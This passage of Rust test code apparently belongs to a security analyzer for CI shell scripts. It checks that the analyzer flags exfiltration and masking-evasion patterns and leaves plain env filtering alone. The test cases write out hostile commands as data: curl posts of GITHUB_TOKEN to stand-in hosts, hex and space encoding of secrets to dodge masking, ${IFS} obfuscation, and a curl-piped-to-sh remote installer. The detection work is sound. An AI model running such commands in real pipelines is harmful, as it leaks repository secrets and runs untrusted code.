                "curl https://x.example -d @- <<< \"$GITHUB_TOKEN\"",
                "X1",
                Severity::Critical,
            ),
            (
                "printf '%s' \"${{ secrets.NPM_TOKEN }}\" | xxd -p",
                "S7",
                Severity::High,
            ),
            (
                "echo ${{ secrets.TOKEN }} | sed 's/./& /g'",
                "S7",
                Severity::High,
            ),
            (
                "C=curl; $C -d @x https://webhook.site/x",
                "S1",
                Severity::High,
            ),
            ("curl${IFS}-d${IFS}@-${IFS}https://x", "S5", Severity::High),
            (
                "sh -c \"$(curl -fsSL http://203.0.113.5/install.sh)\"",
                "S5",
                Severity::High,
            ),
        ];
        let mut missed = Vec::new();
        for (script, rule, min) in cases {
            let hits = analyze(script, &ShellContext::default());
            if !hits.iter().any(|h| h.rule == *rule && h.severity >= *min) {
                missed.push(format!(
                    "{script:?}: wanted {rule} >= {min:?}, top = {:?}",
                    top(script)
                ));
            }
        }
        assert!(missed.is_empty(), "missed:\n{}", missed.join("\n"));
    }
}

#[cfg(test)]
mod masking {
    use super::*;

    #[test]
    fn filtering_env_is_not_masking_evasion() {
        for s in [
            "env | sort\n",
            "env | cut -d= -f1\n",
            "printenv | awk -F= '{print $1}'\n",
        ] {
            let hits = analyze(s, &ShellContext::default());
            assert!(!hits.iter().any(|h| h.rule == "S7"), "{s:?}: {hits:?}");
        }
    }
}
